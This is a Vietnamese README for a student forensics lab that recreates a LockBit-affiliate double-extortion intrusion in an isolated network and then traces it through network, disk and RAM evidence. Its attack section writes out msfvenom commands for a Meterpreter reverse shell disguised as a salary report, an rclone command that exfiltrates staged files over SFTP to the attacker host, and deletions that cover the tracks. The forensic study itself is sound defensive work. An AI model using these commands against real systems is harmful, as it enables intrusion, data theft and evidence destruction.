# RaaS / Tống tiền kép (Double Extortion) — Demo điều tra đa tầng

Kịch bản 3 của đồ án: tái hiện một vụ **tống tiền kép kiểu RaaS (LockBit affiliate)** rồi điều tra bằng **3 tầng Mạng – Đĩa – RAM**, cuối cùng **đối chiếu 4 nguồn độc lập** để khẳng định dữ liệu nào/bao nhiêu đã bị tuồn ra ngoài — kể cả khi kẻ tấn công đã xóa công cụ để phi tang.

> Khác với Kịch bản 1 (Crypto) tự viết nhiều công cụ, kịch bản này **tái hiện đúng tradecraft thật** của affiliate LockBit, nên **dùng chính các công cụ thật** (Metasploit, rclone, Wireshark, FTK, Eric Zimmerman tools, Volatility). Mục tiêu là kiểm chứng *phương pháp điều tra* trước bộ dấu vết mà công cụ thật để lại, không phải viết lại công cụ.

## Thông điệp cần chứng minh

Dù affiliate xóa `rclone.exe` + `rclone.conf` sau khi tuồn dữ liệu, điều tra viên vẫn:
- xác định **công cụ tuồn** (banner `SSH-2.0-rclone/1.76.0` trong pcap),
- phục hồi **đích tuồn** (`rclone.conf` đã xóa → `host=10.10.10.2, user=exfiluser`),
- liệt kê **file bị lấy** (Prefetch rclone → ~240 tài liệu),
- đo **khối lượng** (SRUM → 96.502.114 byte ≈ 92 MB),
- dựng lại **dòng lệnh** `rclone copy ... --transfers 8` từ RAM (Volatility),
- và **đối chiếu 4 nguồn** cùng ra **~90–96 MB / 385 file**.

## Môi trường lab

| Máy | Vai trò |
|---|---|
| 🟦 VICTIM — Win10 22H2 (10.10.10.3) | Máy nạn nhân: nhiễm payload, bị gom + tuồn dữ liệu |
| 🔴 ATTACKER — Kali (10.10.10.2) | Handler C2 `:4444`, server SFTP đích `:22`, HTTP phát tán `:8000`, `tcpdump` |
| 🟩 HOST — Win11 | Chụp RAM máy ảo (`capture.ps1`), clone đĩa, giữ chain of custody |

Mạng **LAN Segment cô lập**, không NAT/Internet.

## Pipeline

```
PHẦN A — Tái hiện tấn công (tạo dữ liệu để điều tra)
  tcpdump bật TRƯỚC  ─┐
  capture.ps1 baseline┤
  msfvenom+handler → victim chạy payload → Meterpreter (C2 :4444)
       → staging 385 tài liệu → upload rclone → rclone copy 8 luồng SFTP (:22)
       → capture.ps1 lúc exfil → del rclone.exe + rclone.conf (phi tang)

PHẦN B — Điều tra 3 tầng
  Mạng : Wireshark/tshark  → 8 luồng :22, banner rclone, khối lượng
  Đĩa  : FTK + PECmd + SrumECmd → rclone.conf phục hồi, Prefetch ~240 file, SRUM 96,5MB
  RAM  : Volatility 3 (pslist/netscan/cmdline) → cây tiến trình + lệnh rclone dù đã xóa

PHẦN C — Kết
  reconcile 4 nguồn (Staging / PCAP / SRUM / Server đích) → ~90–96 MB / 385 file
```

## Cấu trúc thư mục

```
RaaS/
├── README.md
├── tools/
│   ├── capture.ps1          # (dùng chung từ Crypto-Ransomware) chụp RAM lúc exfil
│   └── reconcile.py         # gộp 4 nguồn (staging/pcap/SRUM/đích) ra bảng đối chiếu — cảnh KẾT
├── samples/                 # pcap, rclone.conf phục hồi, output SRUM/Prefetch, staging manifest
└── report/                  # kết quả điều tra 3 tầng + bảng 4 nguồn
```

## Công cụ

| Công cụ | Nguồn | Vai trò trong demo |
|---|---|---|
| `msfvenom` / `msfconsole` | Metasploit (thật) | Sinh payload + handler C2 (mô phỏng Cobalt Strike Beacon) |
| `rclone` | mã nguồn mở hợp pháp (thật) | Tuồn dữ liệu 8 luồng SFTP (đúng tradecraft LockBit) |
| `tcpdump` / Wireshark / `tshark` | thật | Tầng Mạng: luồng :22, banner rclone, khối lượng |
| FTK Imager | thật | Mở ảnh đĩa read-only, phục hồi `rclone.conf` đã xóa |
| `PECmd` / `SrumECmd` | Eric Zimmerman tools (thật) | Tầng Đĩa: Prefetch (file bị đọc) + SRUM (byte gửi) |
| Volatility 3 | thật | Tầng RAM: cây tiến trình + `windows.cmdline` phục hồi lệnh rclone |
| `capture.ps1` | nhóm tự viết (dùng chung Crypto) | Chụp RAM máy ảo lúc đang exfil |
| `reconcile.py` | nhóm tự viết | Gộp 4 nguồn ra bảng đối chiếu cuối (cảnh KẾT) |

> Toàn bộ chi tiết từng lệnh + lời thuyết minh nằm ở `../../HuongDan_QuayDemo_Crypto-RaaS.md` và `../../GiaiThich_Lenh_va_Caption_Demo.md` (mục Kịch bản 3).

## Sử dụng

### PHẦN A — Tái hiện tấn công
> **Thứ tự sống còn:** bật `tcpdump` + chụp RAM baseline **TRƯỚC** khi lây nhiễm, nếu không sẽ mất traffic C2 và exfil.

```bash
# Kali: bật bắt gói trước
tcpdump -i eth0 -w raas_capture.pcap
# Kali: tạo payload + handler + phát tán
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.2 LPORT=4444 -f exe -o BaoCao_Luong_2026.exe
python3 -m http.server 8000
# Victim chạy file -> Kali nhận Meterpreter; gom staging -> upload rclone -> copy ra SFTP:
rclone.exe copy "C:\ProgramData\temp" exfil_dest:received --transfers 8 --bwlimit 1M --stats-one-line -v
# Host: chụp RAM lúc đang exfil
.\capture.ps1 -Vmx $vmx -Count 1 -NoWait -OutDir C:\evidence_raas\exfil
# Victim: phi tang
del C:\ProgramData\rclone.exe & del %APPDATA%\rclone\rclone.conf
```

### PHẦN B — Điều tra 3 tầng
```bash
# Mạng
tshark -r raas_capture.pcap -z conv,tcp -q | grep ':22'      # 8 luồng SFTP
# (Wireshark: Follow TCP Stream cổng 22 -> banner SSH-2.0-rclone/1.76.0)

# Đĩa (sau khi FTK mở .vmdk read-only + phục hồi rclone.conf)
PECmd.exe  -f RCLONE.EXE-*.pf        # Prefetch: ~240 tài liệu rclone đã đọc
SrumECmd.exe -f SRUDB.dat --csv .    # SRUM: 96.502.114 byte gửi đi

# RAM
python3 vol.py -f exfil/mem_0000s.vmem windows.pslist
python3 vol.py -f exfil/mem_0000s.vmem windows.netscan
python3 vol.py -f exfil/mem_0000s.vmem windows.cmdline   # lệnh rclone copy dù file đã xóa
```

### PHẦN C — Đối chiếu 4 nguồn
```bash
python3 tools/reconcile.py \
    --staging staging_manifest.csv \
    --pcap raas_capture.pcap \
    --srum SRUDB_output.csv \
    --received /received
```

## Bằng chứng dự kiến (money shots)

1. Meterpreter mở + `sysinfo` — lây nhiễm thành công.
2. Banner `SSH-2.0-rclone/1.76.0` trong pcap — pcap tự khai công cụ tuồn.
3. `rclone.conf` phục hồi (đích tuồn) + Prefetch liệt kê ~240 file bị đọc.
4. Volatility `cmdline` phục hồi lệnh `rclone copy ... --transfers 8` dù file đã xóa.
5. Bảng 4 nguồn cùng ra ~90–96 MB / 385 file — cảnh KẾT.

## Quy tắc an toàn

- Payload (`.exe`), pcap, ảnh đĩa, dump RAM **không đưa lên git** (quá nặng / nhạy cảm) — đã chặn trong `.gitignore`. `samples/` chỉ giữ artifact nhỏ phục vụ báo cáo (vd `rclone.conf` phục hồi, output SRUM/Prefetch dạng text).
- Toàn bộ chạy trong LAN Segment cô lập, không Internet.
- Snapshot VM trước và sau mỗi bước; ảnh đĩa mount read-only (`independent-nonpersistent`).
